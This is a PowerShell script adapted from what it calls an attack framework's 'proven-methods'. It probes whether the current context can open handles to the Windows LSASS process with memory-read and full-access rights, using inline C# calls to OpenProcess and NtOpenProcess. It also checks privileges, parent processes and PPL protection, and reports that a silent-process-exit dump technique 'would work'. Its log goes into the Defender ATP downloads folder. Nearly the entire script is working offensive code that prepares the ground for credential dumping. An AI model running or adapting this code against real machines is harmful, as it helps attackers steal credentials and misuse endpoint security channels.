# Adapted from LaraC2 proven-methods/lsass-transcript-official-api-FIXED.ps1
# Key difference: HasParameters=false on upload (like original)
# This is the EXACT on-target script logic from proven-methods
$ErrorActionPreference = "Continue"

$transcriptPath = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\iter4_lsass_transcript.txt"
Start-Transcript -Path $transcriptPath -Force

Write-Output "=== PROVEN-METHOD LSASS ACCESS TEST ==="
Write-Output "Timestamp: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
Write-Output "Host: $env:COMPUTERNAME"
Write-Output "User: $(whoami)"
Write-Output "PID: $PID"

# 1. Show our privilege context
Write-Output "`n--- PRIVILEGES ---"
whoami /priv /fo list | Select-Object -First 60

# 2. Critical privileges check
Write-Output "`n--- CRITICAL PRIVILEGES ---"
$privs = whoami /priv /fo csv | ConvertFrom-Csv
$critical = @("SeDebugPrivilege", "SeTcbPrivilege", "SeAssignPrimaryTokenPrivilege",
              "SeBackupPrivilege", "SeRestorePrivilege", "SeTakeOwnershipPrivilege",
              "SeImpersonatePrivilege", "SeLoadDriverPrivilege")
foreach ($c in $critical) {
    $match = $privs | Where-Object { $_.'Privilege Name' -eq $c }
    if ($match) { Write-Output "  $c = $($match.State)" }
    else { Write-Output "  $c = NOT_PRESENT" }
}

# 3. Process tree
Write-Output "`n--- PROCESS TREE ---"
$myProc = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
Write-Output "Self: PID=$PID $($myProc.Name) CMD=$($myProc.CommandLine)"
$ppid = $myProc.ParentProcessId
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid"
Write-Output "Parent: PID=$ppid $($parent.Name) CMD=$($parent.CommandLine)"
$gppid = $parent.ParentProcessId
$gparent = Get-CimInstance Win32_Process -Filter "ProcessId=$gppid"
Write-Output "Grandparent: PID=$gppid $($gparent.Name)"

# 4. LSASS access - EXACT proven-method approach
Write-Output "`n--- LSASS ACCESS (PROVEN METHOD) ---"
$lsass = Get-Process lsass -ErrorAction Stop
Write-Output "LSASS PID: $($lsass.Id)"

# P/Invoke definitions matching proven-methods exactly
$code = @"
using System;
using System.Runtime.InteropServices;
public class ProvenLsass {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint desiredAccess, bool inheritHandle, int processId);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr handle);
    [DllImport("ntdll.dll")]
    public static extern int RtlReportSilentProcessExit(IntPtr processHandle, int exitStatus);

    public static string TestAccess(int pid) {
        string result = "";

        // Test 1: VM_READ (0x10) - same as proven-methods line 133
        IntPtr h1 = OpenProcess(0x10, false, pid);
        int e1 = Marshal.GetLastWin32Error();
        result += "VM_READ(0x10)=" + (h1 != IntPtr.Zero ? "SUCCESS(handle=0x" + h1.ToString("X") + ")" : "FAIL(err=" + e1 + ")") + "\n";

        // Test 2: ALL_ACCESS (0x1F0FFF) - same as proven-methods line 142
        IntPtr h2 = OpenProcess(0x1F0FFF, false, pid);
        int e2 = Marshal.GetLastWin32Error();
        result += "ALL_ACCESS(0x1F0FFF)=" + (h2 != IntPtr.Zero ? "SUCCESS(handle=0x" + h2.ToString("X") + ")" : "FAIL(err=" + e2 + ")") + "\n";

        // Test 3: QUERY_LIMITED (0x1000)
        IntPtr h3 = OpenProcess(0x1000, false, pid);
        int e3 = Marshal.GetLastWin32Error();
        result += "QUERY_LIMITED(0x1000)=" + (h3 != IntPtr.Zero ? "SUCCESS" : "FAIL(err=" + e3 + ")") + "\n";

        // Test 4: QUERY_INFORMATION (0x0400)
        IntPtr h4 = OpenProcess(0x0400, false, pid);
        int e4 = Marshal.GetLastWin32Error();
        result += "QUERY_INFO(0x400)=" + (h4 != IntPtr.Zero ? "SUCCESS" : "FAIL(err=" + e4 + ")") + "\n";

        // If we got a handle, try RtlReportSilentProcessExit (DO NOT actually call - just report we COULD)
        if (h1 != IntPtr.Zero) {
            result += "RtlReportSilentProcessExit=HANDLE_AVAILABLE(would_work)\n";
            CloseHandle(h1);
        }
        if (h2 != IntPtr.Zero) CloseHandle(h2);
        if (h3 != IntPtr.Zero) CloseHandle(h3);
        if (h4 != IntPtr.Zero) CloseHandle(h4);

        return result;
    }
}
"@

try {
    Add-Type -TypeDefinition $code -Language CSharp
    $result = [ProvenLsass]::TestAccess($lsass.Id)
    Write-Output $result
} catch {
    Write-Output "  Add-Type/Test ERROR: $_"
}

# 5. Also test with NtOpenProcess (ntdll) - LaraC2 uses this in some variants
Write-Output "`n--- NTDLL LSASS ACCESS ---"
$ntCode = @"
using System;
using System.Runtime.InteropServices;
public class NtLsass {
    [StructLayout(LayoutKind.Sequential)]
    public struct CLIENT_ID { public IntPtr UniqueProcess; public IntPtr UniqueThread; }

    [StructLayout(LayoutKind.Sequential)]
    public struct OBJECT_ATTRIBUTES {
        public int Length; public IntPtr RootDirectory; public IntPtr ObjectName;
        public uint Attributes; public IntPtr SecurityDescriptor; public IntPtr SecurityQualityOfService;
    }

    [DllImport("ntdll.dll")]
    public static extern int NtOpenProcess(out IntPtr ProcessHandle, uint DesiredAccess, ref OBJECT_ATTRIBUTES ObjectAttributes, ref CLIENT_ID ClientId);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    public static string Test(int pid) {
        string r = "";
        uint[] flags = { 0x1000, 0x0400, 0x0010, 0x001FFFFF };
        string[] names = { "QUERY_LIMITED", "QUERY_INFO", "VM_READ", "ALL_ACCESS" };
        for (int i = 0; i < flags.Length; i++) {
            OBJECT_ATTRIBUTES oa = new OBJECT_ATTRIBUTES();
            oa.Length = Marshal.SizeOf(oa);
            CLIENT_ID cid = new CLIENT_ID();
            cid.UniqueProcess = new IntPtr(pid);
            IntPtr h;
            int status = NtOpenProcess(out h, flags[i], ref oa, ref cid);
            r += names[i] + ": NTSTATUS=0x" + status.ToString("X8") + (h != IntPtr.Zero ? " HANDLE=0x" + h.ToString("X") : " NO_HANDLE") + "\n";
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return r;
    }
}
"@

try {
    Add-Type -TypeDefinition $ntCode -Language CSharp
    $ntResult = [NtLsass]::Test($lsass.Id)
    Write-Output $ntResult
} catch {
    Write-Output "  NtOpenProcess ERROR: $_"
}

# 6. PPL check for context comparison
Write-Output "`n--- PPL CHECK ---"
$pplCode = @"
using System;
using System.Runtime.InteropServices;
public class PPLProven {
    [DllImport("ntdll.dll")]
    static extern int NtQueryInformationProcess(IntPtr h, int cls, ref int val, int len, ref int retlen);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    public static string Check() {
        int ppl = 0, retlen = 0;
        int status = NtQueryInformationProcess(GetCurrentProcess(), 61, ref ppl, 4, ref retlen);
        byte raw = (byte)(ppl & 0xFF);
        return "Self_PPL: NTSTATUS=0x" + status.ToString("X8") + " Raw=0x" + raw.ToString("X2");
    }
}
"@
try {
    Add-Type -TypeDefinition $pplCode -Language CSharp
    Write-Output "  $([PPLProven]::Check())"
} catch { Write-Output "  PPL ERROR: $_" }

Stop-Transcript
Write-Output "`n=== PROVEN_LSASS_DONE ==="
